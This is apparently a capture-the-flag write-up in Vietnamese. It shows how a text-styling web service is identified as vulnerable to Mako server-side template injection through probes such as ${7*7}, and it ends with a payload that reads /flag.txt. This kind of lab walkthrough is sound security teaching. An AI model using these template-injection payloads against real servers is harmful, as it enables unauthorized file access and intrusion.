# Black Box

Chức năng: Điền text và server xuất ra các kiểu chữ khác nhau:

![alt text](image.png)

Ta nghĩ đến SSTI

Thử với: `${7*7}`

![alt text](image-1.png)

Xác nhận nó bị SSTI

Bây giờ cần biết nó loại nào

![alt text](image-2.png)

Test với `{{7*7}}`

![alt text](image-3.png)

Và với `${"z".join("ab")}`

![alt text](image-4.png)

Xác nhận nó bị Mako SSTI

Tìm kiếm payload khai thác Mako SSTI và đọc flag

`${open("/flag.txt").read()}`

![alt text](image-5.png)